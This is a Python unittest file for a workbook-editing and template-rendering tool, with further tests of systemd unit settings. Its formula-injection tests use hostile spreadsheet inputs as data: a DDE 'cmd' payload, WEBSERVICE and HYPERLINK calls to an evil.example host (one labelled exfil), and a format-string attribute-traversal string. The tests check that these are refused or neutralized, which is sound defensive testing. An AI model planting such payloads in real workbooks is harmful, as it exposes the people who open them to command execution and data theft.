"""Wave 22C tests:
1. ``operating/doc_excel_ops.py`` wired into ``plx.edit_document`` (``add_sheet``,
   ``append_rows``, ``named_cells``) with formula-injection, XML control-char, size-cap,
   people-exclusion, and ``mask_served`` safety over both private ``file:`` and SharePoint
   ``sharepoint://`` targets.
2. ``operating/repo_templates.py`` & ``templates/petra/`` wired into ``plx.template``
   (``list``, ``get``, ``render``) returning downloadable private ``file:f_<id>`` workbooks
   and Markdown drafts, integrated with ``assistant_tools.documents``.
3. VM vs Spark systemd distribution, ``plx-bg.slice`` harmonization, ``plx-bare-mentions``
   worker cap, ``plx-assist-worker.timer`` fork-storm fix, and ``plx-learning.service``
   load-gate stamp path fix.

Evidence: ``isolated-fixture``.
"""
from __future__ import annotations

import io
from pathlib import Path
import re
import subprocess
import sys
import tempfile
import unittest
import zipfile

from operating import doc_edit, doc_excel_ops as deo
from operator_api import assistant_tools as at
from operator_api.tests.test_instruct import Guard, World
from operator_api.tests.test_templates_and_bc_quote_writes import (
    ANA,
    BEN,
    _ManualStoreStub,
    _make_xlsx_with_formula,
    _reader,
)

EXCLUDED_EMAIL = "x@plx.example"

ROOT = Path(__file__).resolve().parents[2]
DEPLOY = ROOT / "deploy"


def _make_xlsx_with_defined_name() -> bytes:
    """Create a minimal valid .xlsx workbook with definedNames (CustomerName -> Quote!$B$2,
    UnitQty -> Quote!$B$4) and a live formula in Quote!D4 (=B4*C4)."""
    base = _make_xlsx_with_formula("Bluefin", 25, "12.00")
    with zipfile.ZipFile(io.BytesIO(base), "r") as src:
        book_xml = src.read("xl/workbook.xml").decode("utf-8")
        book_xml = book_xml.replace(
            "</sheets>",
            "</sheets><definedNames>"
            '<definedName name="CustomerName">Quote!$B$2</definedName>'
            '<definedName name="UnitQty">Quote!$B$4</definedName>'
            "</definedNames>",
            1,
        )
        out = io.BytesIO()
        with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as dst:
            for info in src.infolist():
                if info.filename == "xl/workbook.xml":
                    dst.writestr(info, book_xml.encode("utf-8"))
                else:
                    dst.writestr(info, src.read(info.filename))
        return out.getvalue()


class Wave22CExcelOpsInEditDocumentTests(unittest.TestCase):
    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.root = Path(self._tmp.name)
        self.ana = _reader(ANA)
        self.ben = _reader(BEN)
        self.guard = Guard()
        self.backend = World()
        self.backend.people_guard = lambda: self.guard
        self.backend.autopilot_guard = self.guard
        self.backend.autopilot_write_state = self.root / "autopilot-write"
        self.backend.autopilot_owner = lambda r: r.session.subject_oid == ANA[1]
        self.backend.writes_environ = {}
        self.backend.template_store = lambda: _ManualStoreStub()
        self.backend.template_roles = lambda r: (set(), set())
        self.xlsx = _make_xlsx_with_defined_name()

    def tearDown(self) -> None:
        self._tmp.cleanup()

    def _edit_tool(self, reader):
        return {t.spec["name"]: t for t in self.backend.prepared_tools(reader)}["plx.edit_document"]

    def _seed_own_xlsx(self, name: str = "workbook.xlsx") -> str:
        row = self.backend._uploads().prepare(
            self.ana.key, name=name, kind="xlsx", data=self.xlsx, target=None, people=[],
        )
        return f"file:{row['file_id']}"

    def test_add_sheet_append_rows_and_named_cells_on_private_file(self) -> None:
        citation = self._seed_own_xlsx("pricing.xlsx")
        tool = self._edit_tool(self.ana)

        # 1. add_sheet with safe summary formula
        res1 = tool.call({
            "citation": citation,
            "add_sheet": {
                "name": "Margin Summary",
                "title": "Q4 Margin Rollup",
                "headers": ["SKU", "Units", "Revenue"],
                "rows": [
                    ["SKU-100", 10, "$250.00"],
                    ["SKU-200", 20, "$600.00"],
                ],
                "formulas": {"Units": "SUM", "Revenue": "SUM"},
            },
            "reason": "Add executive summary tab",
        })
        self.assertNotIn("refused", res1, res1)
        self.assertTrue(res1["citation"].startswith("file:f_"))
        self.assertIn("sheet:Margin Summary", res1["diff"][0]["field"])

        bytes1 = self.backend._uploads().file(self.ana.key, res1["citation"][len("file:"):])
        meta1 = deo.inspect_workbook(bytes1)
        self.assertEqual(meta1["sheet_names"], ["Quote", "Margin Summary"])
        ms = next(s for s in meta1["sheets"] if s["name"] == "Margin Summary")
        self.assertEqual(ms["formula_count"], 2)

        # Original tab formula preserved intact
        with zipfile.ZipFile(io.BytesIO(bytes1)) as zf:
            self.assertIn("<f>B4*C4</f>", zf.read("xl/worksheets/sheet1.xml").decode("utf-8"))

        # 2. append_rows to the new sheet
        res2 = tool.call({
            "citation": res1["citation"],
            "append_rows": {
                "sheet": "Margin Summary",
                "rows": [{"SKU": "SKU-300", "Units": 15, "Revenue": "$450.00"}],
            },
            "reason": "Append third SKU line",
        })
        self.assertNotIn("refused", res2, res2)
        bytes2 = self.backend._uploads().file(self.ana.key, res2["citation"][len("file:"):])
        meta2 = deo.inspect_workbook(bytes2)
        ms2 = next(s for s in meta2["sheets"] if s["name"] == "Margin Summary")
        self.assertEqual(ms2["row_count"], 4)  # 2 data + 1 total + 1 appended

        # 3. named_cells updates defined names without overwriting formulas
        res3 = tool.call({
            "citation": res2["citation"],
            "named_cells": {"CustomerName": "Northwind Co", "UnitQty": 42},
            "reason": "Update defined-name customer and quantity",
        })
        self.assertNotIn("refused", res3, res3)
        self.assertEqual(len(res3["diff"]), 2)
        self.assertEqual(res3["diff"][0]["before"], "Bluefin")
        self.assertEqual(res3["diff"][0]["after"], "Northwind Co")
        bytes3 = self.backend._uploads().file(self.ana.key, res3["citation"][len("file:"):])
        with zipfile.ZipFile(io.BytesIO(bytes3)) as zf:
            s1 = zf.read("xl/worksheets/sheet1.xml").decode("utf-8")
            self.assertIn("Northwind Co", s1)
            self.assertIn("<v>42</v>", s1)
            self.assertIn("<f>B4*C4</f>", s1)

        # Attempting to overwrite a formula cell via named_cells is refused
        refused_formula = tool.call({
            "citation": res3["citation"],
            "named_cells": {"Quote!D4": 999},
            "reason": "Attempt formula overwrite",
        })
        self.assertIn("refused", refused_formula)

    def test_sharepoint_etag_safe_file_replace_works_with_excel_ops(self) -> None:
        sp_cite = "sharepoint://b!drv1/01ITEM@etag-v7"
        self.backend.prepared_doc_read = lambda r, c: ("Pricing.xlsx", self.xlsx, "etag-v7")
        tool = self._edit_tool(self.ana)

        res = tool.call({
            "citation": sp_cite,
            "named_cells": {"CustomerName": "Summit Labs"},
            "reason": "Update customer cell on SharePoint workbook",
        })
        self.assertNotIn("refused", res, res)
        self.assertIn("prepared_id", res)
        self.assertIn("edited_copy", res)
        self.assertEqual(res["diff"][0]["after"], "Summit Labs")

    def test_formula_injection_xml_control_chars_caps_and_mask_served(self) -> None:
        citation = self._seed_own_xlsx("safe.xlsx")
        tool = self._edit_tool(self.ana)

        # Raw '=' strings in rows / named_cells NEVER become executable <f> tags
        res = tool.call({
            "citation": citation,
            "add_sheet": {
                "name": "Untrusted\x07Tab",
                "headers": ["Label", "Note"],
                "rows": [["=SUM(A1:A5)", "=cmd|' /C calc'!A0\x01\x02"]],
            },
            "reason": "Test raw formula neutralization and control char stripping",
        })
        self.assertNotIn("refused", res, res)
        new_bytes = self.backend._uploads().file(self.ana.key, res["citation"][len("file:"):])
        with zipfile.ZipFile(io.BytesIO(new_bytes)) as zf:
            s2 = zf.read("xl/worksheets/sheet2.xml").decode("utf-8")
            self.assertNotIn("<f>", s2)
            self.assertIn('t="inlineStr"', s2)
            self.assertNotIn("\x01", s2)
            self.assertNotIn("\x02", s2)
            self.assertNotIn("\x07", zf.read("xl/workbook.xml").decode("utf-8"))

        # Disallowed functions in add_sheet.formulas are strictly refused
        for bad_expr in (
            "=WEBSERVICE(\"https://evil.example/x\")",
            "=HYPERLINK(\"http://evil.example\", \"click\")",
            "=cmd|' /C calc'!A0",
            "=INDIRECT(\"A1\")",
            "=[other.xlsx]Sheet1!A1",
        ):
            bad = tool.call({
                "citation": citation,
                "add_sheet": {
                    "name": "BadFormula",
                    "headers": ["A", "B"],
                    "rows": [[1, 2]],
                    "formulas": {"B": bad_expr},
                },
                "reason": "Disallowed formula test",
            })
            self.assertIn("refused", bad, bad_expr)

        # Row cap enforced
        too_many = tool.call({
            "citation": citation,
            "add_sheet": {
                "name": "Huge",
                "headers": ["A"],
                "rows": [[i] for i in range(doc_edit.MAX_EXCEL_ROWS + 1)],
            },
            "reason": "Row cap test",
        })
        self.assertIn("refused", too_many)

        # A person named in a nested add_sheet payload is the reader's own edit: made
        # (A mention is not the excluded person's data)
        excl = tool.call({
            "citation": citation,
            "add_sheet": {
                "name": "Contacts",
                "headers": ["Email"],
                "rows": [[EXCLUDED_EMAIL]],
            },
            "reason": "Named person check",
        })
        self.assertNotIn("refused", excl, excl)
        self.assertEqual(excl["diff"][0]["field"], "sheet:Contacts")

        # Payment card number is masked via mask_served in both written cell and diff
        card_res = tool.call({
            "citation": citation,
            "named_cells": {"CustomerName": "Card 4532 0151 1283 0366"},
            "reason": "Card mask check",
        })
        self.assertNotIn("refused", card_res, card_res)
        self.assertNotIn("4532 0151 1283 0366", str(card_res["diff"]))
        self.assertIn("0366", str(card_res["diff"]))
        masked_bytes = self.backend._uploads().file(self.ana.key, card_res["citation"][len("file:"):])
        self.assertNotIn("4532 0151 1283 0366", doc_edit.text_of("safe.xlsx", masked_bytes))

        # Non-.xlsx file refuses structured Excel ops
        txt_row = self.backend._uploads().prepare(
            self.ana.key, name="notes.docx", kind="docx", data=b"not-xlsx", target=None, people=[],
        )
        non_xlsx = tool.call({
            "citation": f"file:{txt_row['file_id']}",
            "add_sheet": {"name": "S", "headers": ["A"], "rows": [[1]]},
            "reason": "Wrong file kind",
        })
        self.assertIn("refused", non_xlsx)

    def test_neon_p0_p1_formula_placeholder_bypass_quotes_history_bounds_and_masking(self) -> None:
        from xml.etree import ElementTree as ET
        from operating import repo_templates as rt

        citation = self._seed_own_xlsx("adversarial.xlsx")
        tool = self._edit_tool(self.ana)

        # P0-1: placeholder expansion bypass, Python format attribute traversal, and stray braces
        for target_key, bad_expr in (
            ("E", '=WEBSERVIC{col}("https://evil.example/exfil")'),
            ("B", "={col.__class__.__name__}"),
            ("B", "=SUM({1,2})"),
            ("B4", "=SUM({col}{first}:{col}{last})"),
        ):
            res = tool.call({
                "citation": citation,
                "add_sheet": {
                    "name": "BypassCheck",
                    "headers": ["A", "B", "C", "D", "E"],
                    "rows": [[1, 2, 3, 4, 5]],
                    "formulas": {target_key: bad_expr},
                },
                "reason": "Adversarial formula placeholder test",
            })
            self.assertIn("refused", res, (target_key, bad_expr))

        # Valid column-keyed placeholder formula still expands cleanly
        ok_ph = tool.call({
            "citation": citation,
            "add_sheet": {
                "name": "ValidPlaceholders",
                "headers": ["Item", "Amount"],
                "rows": [["A", 10], ["B", 25]],
                "formulas": {"Amount": "=SUM({col}{first}:{col}{last})"},
            },
            "reason": "Valid placeholder formula test",
        })
        self.assertNotIn("refused", ok_ph, ok_ph)
        ok_bytes = self.backend._uploads().file(self.ana.key, ok_ph["citation"][len("file:"):])
        with zipfile.ZipFile(io.BytesIO(ok_bytes)) as zf:
            self.assertIn("<f>SUM(B2:B3)</f>", zf.read("xl/worksheets/sheet2.xml").decode("utf-8"))

        # P0-2: double quotes in worksheet name produce valid parseable xl/workbook.xml
        quoted = tool.call({
            "citation": citation,
            "add_sheet": {
                "name": 'Q4 "Final" Rollup',
                "headers": ["SKU", "Qty"],
                "rows": [["SKU-1", 5]],
            },
            "reason": "Quoted sheet name XML validity test",
        })
        self.assertNotIn("refused", quoted, quoted)
        q_bytes = self.backend._uploads().file(self.ana.key, quoted["citation"][len("file:"):])
        with zipfile.ZipFile(io.BytesIO(q_bytes)) as zf:
            wb_xml = zf.read("xl/workbook.xml").decode("utf-8")
            root = ET.fromstring(wb_xml)
            names = [el.attrib["name"] for el in root.iter() if el.tag.endswith("}sheet")]
            self.assertIn('Q4 "Final" Rollup', names)

        # Also verify repo_templates._pack_xlsx escapes quotes in sheet names
        packed = rt._pack_xlsx([('Summary "v2"', rt._build_sheet_xml({}, col_widths=()))])
        with zipfile.ZipFile(io.BytesIO(packed)) as zf:
            root = ET.fromstring(zf.read("xl/workbook.xml"))
            names = [el.attrib["name"] for el in root.iter() if el.tag.endswith("}sheet")]
            self.assertEqual(names, ['Summary "v2"'])

        # P0-3: reserved Excel worksheet name "History" is disambiguated
        self.assertEqual(deo.sanitize_sheet_name("History"), "History Log")
        self.assertEqual(deo.sanitize_sheet_name("history"), "History Log")
        hist = tool.call({
            "citation": citation,
            "add_sheet": {"name": "History", "headers": ["Event"], "rows": [["Created"]]},
            "reason": "Reserved History tab test",
        })
        self.assertNotIn("refused", hist, hist)
        h_bytes = self.backend._uploads().file(self.ana.key, hist["citation"][len("file:"):])
        self.assertIn("History Log", deo.inspect_workbook(h_bytes)["sheet_names"])
        self.assertNotIn("History", deo.inspect_workbook(h_bytes)["sheet_names"])

        # P1-4: out-of-bounds cell/column refs in add_sheet.formulas are refused
        for oob_key in ("XFD5", "ZZZ9999999", "A999999", "XFD"):
            oob = tool.call({
                "citation": citation,
                "add_sheet": {
                    "name": "OOB",
                    "headers": ["A", "B"],
                    "rows": [[1, 2]],
                    "formulas": {oob_key: "=SUM(A2:A2)"},
                },
                "reason": "Out-of-bounds formula target test",
            })
            self.assertIn("refused", oob, oob_key)

        # P1-5: card numbers and doubt marks inside formula expressions are masked/stripped
        f_mask = tool.call({
            "citation": citation,
            "add_sheet": {
                "name": "MaskedFormula",
                "headers": ["A", "B"],
                "rows": [[1, 2]],
                "formulas": {"B4": '=IF(A2>0, "Card 4532 0151 1283 0366 (unverified)", "OK")'},
            },
            "reason": "Mask card number in formula expression",
        })
        self.assertNotIn("refused", f_mask, f_mask)
        fm_bytes = self.backend._uploads().file(self.ana.key, f_mask["citation"][len("file:"):])
        with zipfile.ZipFile(io.BytesIO(fm_bytes)) as zf:
            s2 = zf.read("xl/worksheets/sheet2.xml").decode("utf-8")
            self.assertNotIn("4532 0151 1283 0366", s2)
            self.assertNotIn("(unverified)", s2)


class Wave22CRepoTemplatesInPlxTemplateTests(unittest.TestCase):
    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.root = Path(self._tmp.name)
        self.ana = _reader(ANA)
        self.guard = Guard()
        self.backend = World()
        self.backend.people_guard = lambda: self.guard
        self.backend.autopilot_guard = self.guard
        self.backend.autopilot_write_state = self.root / "autopilot-write"
        self.backend.autopilot_owner = lambda r: r.session.subject_oid == ANA[1]
        self.backend.writes_environ = {}
        self.backend.template_store = lambda: _ManualStoreStub()
        self.backend.template_roles = lambda r: (set(), set())

    def tearDown(self) -> None:
        self._tmp.cleanup()

    def _template_tool(self):
        return {t.spec["name"]: t for t in self.backend.assistant_tools(self.ana)}["plx.template"]

    def _edit_tool(self):
        return {t.spec["name"]: t for t in self.backend.prepared_tools(self.ana)}["plx.edit_document"]

    def test_list_and_get_surface_repo_templates_with_filtering_and_guard(self) -> None:
        tpl = self._template_tool()
        listed = tpl.call({"action": "list"})
        self.assertNotIn("refused", listed, listed)
        repo_ids = {r["repo_id"] for r in listed.get("repo_templates", [])}
        self.assertIn("gallon_quote_tiers", repo_ids)
        self.assertIn("formula_cost_sheet", repo_ids)
        self.assertIn("po_eta_followup", repo_ids)

        # doc_type filter
        quotes = tpl.call({"action": "list", "doc_type": "quote"})
        self.assertEqual([r["repo_id"] for r in quotes.get("repo_templates", [])], ["gallon_quote_tiers"])

        # get by repo:<id> and bare id
        got = tpl.call({"action": "get", "template_id": "repo:gallon_quote_tiers"})
        self.assertEqual(got["source"], "repo")
        self.assertEqual(got["format"], ".xlsx")
        self.assertEqual([t["name"] for t in got["tabs"]],
                         ["Summary", "Tier Pricing", "Formula Costing", "Batch & Stock"])
        self.assertIn("fx_rate", got["required_fields"])

        got_bare = tpl.call({"action": "get", "template_id": "po_eta_followup"})
        self.assertEqual(got_bare["source"], "repo")
        self.assertEqual(got_bare["format"], ".md")
        self.assertIn("po_number", got_bare["placeholders"])

        # The repo's own templates name nobody: listed and read whatever the exclusion list
        self.backend.people_guard = lambda: None
        self.assertTrue(tpl.call({"action": "list"})["repo_templates"])
        self.assertEqual(tpl.call({"action": "get", "template_id": "repo:gallon_quote_tiers"})
                         ["source"], "repo")

    def test_render_quote_workbook_and_markdown_draft_and_chain_edit(self) -> None:
        tpl = self._template_tool()
        edit = self._edit_tool()

        # Missing FX attribution refuses fail-closed
        bad_fx = tpl.call({
            "action": "render",
            "template_id": "repo:gallon_quote_tiers",
            "data": {"quote_number": "QT-2026-01", "customer_name": "Harbor Co"},
        })
        self.assertIn("refused", bad_fx)

        # Render full dual-currency live-formula workbook
        rendered = tpl.call({
            "action": "render",
            "template_id": "repo:gallon_quote_tiers",
            "name": "Harbor Gallon Quote",
            "data": {
                "quote_number": "QT-2026-099",
                "quote_date": "2026-12-03",
                "customer_name": "Harbor Naturals",
                "item_code": "SKU-GAL-01",
                "item_name": "Botanical Wash 1 Gal",
                "fx_rate": "1.3850",
                "fx_source": "Bank of Canada daily noon rate",
                "fx_date": "2026-12-03",
                "formula_components": [
                    {"component_code": "RM-01", "description": "Base Surfactant", "category": "Raw Material",
                     "qty_per_unit": "0.5", "uom": "KG", "unit_cost": "4.20", "currency": "CAD"},
                ],
                "tiers": [
                    {"min_qty": 250, "target_margin_pct": 35.0},
                    {"min_qty": 1000, "target_margin_pct": 30.0},
                ],
            },
        })
        self.assertNotIn("refused", rendered, rendered)
        self.assertTrue(rendered["file_id"].startswith("f_"))
        self.assertEqual(rendered["citation"], f"file:{rendered['file_id']}")
        self.assertEqual(rendered["name"], "Harbor Gallon Quote.xlsx")
        self.assertEqual(rendered["tabs"], ["Summary", "Tier Pricing", "Formula Costing", "Batch & Stock"])

        raw_xlsx = self.backend._uploads().file(self.ana.key, rendered["file_id"])
        self.assertIsNotNone(raw_xlsx)
        meta = deo.inspect_workbook(raw_xlsx)
        self.assertEqual(meta["sheet_names"], ["Summary", "Tier Pricing", "Formula Costing", "Batch & Stock"])
        self.assertGreater(sum(s["formula_count"] for s in meta["sheets"]), 10)

        # Rendered workbook is included by assistant_tools.documents()
        docs = at.documents([{"type": "tool_call", "name": "mcp__plx__plx.template", "result": rendered}])
        self.assertEqual(len(docs), 1)
        self.assertEqual(docs[0]["download_url"], rendered["download_url"])

        # Can chain plx.edit_document on the rendered file: citation
        chained = edit.call({
            "citation": rendered["citation"],
            "add_sheet": {
                "name": "Notes",
                "headers": ["Topic", "Detail"],
                "rows": [["Freight", "FOB Origin"]],
            },
            "reason": "Add freight note tab",
        })
        self.assertNotIn("refused", chained, chained)

        # Render Markdown template
        md = tpl.call({
            "action": "render",
            "template_id": "repo:po_eta_followup",
            "data": {"po_number": "PO-9991", "supplier_name": "Coastal Packaging"},
        })
        self.assertNotIn("refused", md, md)
        self.assertEqual(md["format"], ".md")
        self.assertIn("PO-9991", md["text"])
        self.assertIn("[TBD - confirm eta_date]", md["text"])

        # A person named in the render data is rendered like any other value
        excl = tpl.call({
            "action": "render",
            "template_id": "repo:po_eta_followup",
            "data": {"po_number": "PO-9992", "supplier_contact": EXCLUDED_EMAIL},
        })
        self.assertNotIn("refused", excl, excl)
        self.assertIn("PO-9992", excl["text"])

        # P1-6: malformed nested render data returns clean refused dict (never TypeError/AttributeError)
        for bad_data in (
            {"fx_rate": "1.38", "fx_source": "BoC", "fx_date": "2026-12-03", "tiers": ["not-a-dict"]},
            {"fx_rate": "1.38", "fx_source": "BoC", "fx_date": "2026-12-03", "formula_components": 123},
        ):
            bad_res = tpl.call({
                "action": "render",
                "template_id": "repo:gallon_quote_tiers",
                "data": bad_data,
            })
            self.assertIn("refused", bad_res, bad_data)

        # P1-6: custom_name on Markdown render is masked via mask_served
        masked_md = tpl.call({
            "action": "render",
            "template_id": "repo:po_eta_followup",
            "name": "PO Card 4532 0151 1283 0366 (unverified)",
            "data": {"po_number": "PO-9993", "supplier_name": "Coastal"},
        })
        self.assertNotIn("refused", masked_md, masked_md)
        self.assertNotIn("4532 0151 1283 0366", masked_md["name"])
        self.assertNotIn("(unverified)", masked_md["name"])


class Wave22CVmSparkSystemdTests(unittest.TestCase):
    def test_plx_bg_slice_rendered_and_harmonized(self) -> None:
        slice_path = DEPLOY / "systemd" / "plx-bg.slice"
        text = slice_path.read_text(encoding="utf-8")
        self.assertRegex(text, r"(?m)^MemoryHigh=16G$")
        self.assertRegex(text, r"(?m)^MemoryMax=20G$")
        with tempfile.TemporaryDirectory() as tmp:
            env = Path(tmp, "deploy.env")
            env.write_text("PLX_USER=someone\nPLX_HOME=/srv/someone\nPLX_RELEASES=/srv/rel\n")
            subprocess.run(
                [sys.executable, str(DEPLOY / "render.py"), "--out", f"{tmp}/out", "--env", str(env)],
                check=True, capture_output=True,
            )
            self.assertTrue((Path(tmp) / "out" / "plx-bg.slice").is_file())

    def test_bare_mentions_workers_capped_at_4_and_in_bg_slice(self) -> None:
        text = (DEPLOY / "systemd" / "plx-bare-mentions.service").read_text(encoding="utf-8")
        self.assertIn("--workers 4", text)
        self.assertNotIn("--workers 16", text)
        self.assertRegex(text, r"(?m)^Slice=plx-bg\.slice$")
        self.assertRegex(text, r"(?m)^CPUQuota=200%$")

    def test_background_vm_jobs_moved_into_plx_bg_slice_with_quota_and_nice15(self) -> None:
        units = (
            "plx-business-comms-recheck.service",
            "plx-doc-style.service",
            "plx-sheet-readings.service",
            "plx-system-activity.service",
            "plx-daily-changes.service",
            "plx-work-graph.service",
            "plx-assist-job.service",
            "plx-assist-plan.service",
            "plx-assist-score.service",
            "plx-assist-routines.service",
            "plx-assist-workflows.service",
            "plx-assist-precedents.service",
        )
        for name in units:
            text = (DEPLOY / "systemd" / name).read_text(encoding="utf-8")
            self.assertRegex(text, r"(?m)^Slice=plx-bg\.slice$", name)
            self.assertRegex(text, r"(?m)^CPUQuota=200%$", name)
            self.assertRegex(text, r"(?m)^Nice=15$", name)

    def test_assist_worker_timer_avoids_fork_storm(self) -> None:
        text = (DEPLOY / "systemd" / "plx-assist-worker.timer").read_text(encoding="utf-8")
        self.assertRegex(text, r"(?m)^OnUnitInactiveSec=20s$")
        self.assertRegex(text, r"(?m)^AccuracySec=5s$")

    def test_learning_service_allows_load_gate_stamp_writes(self) -> None:
        text = (DEPLOY / "systemd" / "plx-learning.service").read_text(encoding="utf-8")
        rw_lines = re.findall(r"(?m)^ReadWritePaths=(.+)$", text)
        joined = " ".join(rw_lines)
        self.assertIn("/data/plx-state/learning", joined)
        self.assertIn("/var/lib/plx-ops/load-gate", joined)


def setUpModule():
    # the service accounts deploy/service-users.json names, on a test host that lacks them
    from tests import hermetic_accounts
    hermetic_accounts.install()


def tearDownModule():
    from tests import hermetic_accounts
    hermetic_accounts.uninstall()


if __name__ == "__main__":
    unittest.main()
